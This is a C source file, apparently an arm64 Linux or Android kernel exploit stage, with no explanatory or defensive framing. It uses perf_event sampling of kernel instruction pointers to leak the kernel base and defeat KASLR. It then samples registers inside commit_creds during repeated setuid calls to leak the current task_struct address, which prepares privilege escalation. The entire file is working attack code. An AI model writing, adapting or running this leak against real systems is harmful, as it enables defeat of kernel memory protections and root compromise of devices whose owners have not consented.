#define _GNU_SOURCE
#include <linux/perf_event.h>
#include <sys/syscall.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sched.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include <errno.h>
#include <sys/prctl.h>
#include <fcntl.h>

#define TEXT 0xffffff8008080000ULL
#define CC_OFF 0x68534ULL     /* commit_creds - _text */

static long perf_open(struct perf_event_attr *a, pid_t pid, int cpu, int grp, unsigned long flags) {
    return syscall(__NR_perf_event_open, a, pid, cpu, grp, flags);
}

static uint64_t perf_text_base(void) {
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof attr);
    attr.type = PERF_TYPE_SOFTWARE;
    attr.size = sizeof attr;
    attr.config = PERF_COUNT_SW_CPU_CLOCK;
    attr.sample_period = 1;
    attr.sample_type = PERF_SAMPLE_IP;
    attr.disabled = 1;
    attr.exclude_user = 1;
    attr.exclude_hv = 1;
    int fd = (int)perf_open(&attr, 0, -1, -1, 0);
    if (fd < 0) { printf("[perf] open errno=%d\n", errno); return 0; }
    long pg = sysconf(_SC_PAGESIZE);
    size_t len = (size_t)pg * 1025;
    void *b = mmap(NULL, len, PROT_READ|PROT_WRITE, MAP_SHARED, fd, 0);
    if (b == MAP_FAILED) { printf("[perf] mmap fail errno=%d\n", errno); close(fd); return 0; }
    struct perf_event_mmap_page *meta = (struct perf_event_mmap_page*)b;
    char *d = (char*)b + pg;
    size_t ds = len - (size_t)pg;
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    for (int i = 0; i < 200000; i++) sched_yield();
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    uint64_t min_ip = ~0ULL;
    int samples = 0;
    uint64_t head = meta->data_head;
    __sync_synchronize();
    uint64_t tail = meta->data_tail;
    while (tail < head) {
        struct perf_event_header *h = (struct perf_event_header*)(d + (tail % ds));
        if (h->size < 8 || h->size > ds) break;
        if (h->type == PERF_RECORD_SAMPLE && h->size >= 16) {
            uint64_t ip = *(uint64_t*)(h+1);
            if (ip >= 0xffffff8000000000ULL && ip < min_ip) min_ip = ip;
            samples++;
        }
        tail += h->size;
    }
    meta->data_tail = tail;
    close(fd);
    munmap(b, len);
    printf("[perf] samples=%d min_ip=0x%llx\n", samples, (unsigned long long)min_ip);
    if (min_ip == ~0ULL) return 0;
    return min_ip & ~0x1fffffULL;
}

static uint64_t perf_find_task(uint64_t text) {
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof attr);
    attr.type = PERF_TYPE_HARDWARE;
    attr.size = sizeof attr;
    attr.config = PERF_COUNT_HW_CPU_CYCLES;
    attr.sample_period = 2000;
    attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    attr.sample_regs_intr = (1ULL << 32) - 1;   /* x0..x30 + sp 全采样 */
    attr.disabled = 1;
    attr.exclude_user = 1;
    attr.exclude_hv = 1;
    attr.exclude_idle = 1;
    attr.wakeup_events = 1;
    int fd = (int)perf_open(&attr, getpid(), 3, -1, 0);
    if (fd < 0) { printf("[task] open errno=%d\n", errno); return 0; }
    long pg = sysconf(_SC_PAGESIZE);
    size_t len = (size_t)pg * 33;
    void *b = mmap(NULL, len, PROT_READ|PROT_WRITE, MAP_SHARED, fd, 0);
    if (b == MAP_FAILED) { printf("[task] mmap fail\n"); close(fd); return 0; }
    struct perf_event_mmap_page *meta = (struct perf_event_mmap_page*)b;
    uint8_t *ring = (uint8_t*)b + meta->data_offset;
    size_t rs = meta->data_size;
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    int myuid = getuid();
    for (int i = 0; i < 1200; i++) setuid(myuid);
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    __sync_synchronize();

    uint64_t lo_ip = text + CC_OFF + 0x18;   /* mrs x21, sp_el0 之后 */
    uint64_t hi_ip = text + CC_OFF + 0x100;
    uint64_t cand[64]; int nc = 0, hits = 0, nsamp = 0;
    uint64_t head = meta->data_head;
    uint64_t tail = 0;
    while (tail + sizeof(struct perf_event_header) <= head) {
        struct perf_event_header h;
        uint64_t off = tail & (rs - 1);
        if (off + sizeof(h) <= rs) memcpy(&h, ring + off, sizeof(h));
        else {
            uint8_t bb[sizeof(h)]; size_t f = (size_t)(rs - off);
            memcpy(bb, ring + off, f); memcpy(bb + f, ring, sizeof(h) - f);
            memcpy(&h, bb, sizeof(h));
        }
        if (h.size < sizeof(h) || tail + h.size > head) break;
        if (h.type == PERF_RECORD_SAMPLE) {
            uint64_t pos = tail + sizeof(h);
            uint64_t ip = 0, abi = 0;
            memcpy(&ip, ring + ((pos) & (rs-1)), 8);
            memcpy(&abi, ring + ((pos+8) & (rs-1)), 8);
            nsamp++;
            if (nsamp <= 40) {
                uint64_t x21 = 0;
                memcpy(&x21, ring + ((pos + 16 + 21ULL*8) & (rs-1)), 8);
                printf("  ip_off=0x%llx abi=%llu x21=0x%llx\n",
                       (unsigned long long)(ip - text), (unsigned long long)abi,
                       (unsigned long long)x21);
            }
            if (abi == 2 && ip >= lo_ip && ip < hi_ip) {
                uint64_t x21 = 0;
                uint64_t rp = pos + 16 + (uint64_t)21*8;   /* 第 21 个寄存器 = x21 */
                memcpy(&x21, ring + (rp & (rs-1)), 8);
                hits++;
                if (x21 >= 0xffffff8000000000ULL) {
                    int seen = 0;
                    for (int i = 0; i < nc; i++) if (cand[i] == x21) { seen = 1; break; }
                    if (!seen && nc < 64) cand[nc++] = x21;
                }
            }
        }
        tail += h.size;
    }
    close(fd);
    munmap(b, len);
    printf("[task] samples=%d hits=%d distinct=%d\n", nsamp, hits, nc);
    for (int i = 0; i < nc && i < 8; i++)
        printf("[task]   x21[%d]=0x%llx\n", i, (unsigned long long)cand[i]);
    if (nc == 1 && hits >= 2) return cand[0];
    return 0;
}

int main(void) {
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(3, &set);
    sched_setaffinity(0, sizeof(set), &set);
    printf("[main] TEXT=0x%llx commit_creds_off=0x%llx\n",
           (unsigned long long)TEXT, (unsigned long long)CC_OFF);
    uint64_t base = perf_text_base();
    if (!base) { printf("[main] KASLR leak failed\n"); return 1; }
    uint64_t text = base + 0x80000;
    uint64_t slide = text - TEXT;
    printf("[main] base=0x%llx text=0x%llx slide=0x%llx\n",
           (unsigned long long)base, (unsigned long long)text, (unsigned long long)slide);
    uint64_t task = perf_find_task(text);
    printf("[main] task=0x%llx\n", (unsigned long long)task);
    return 0;
}
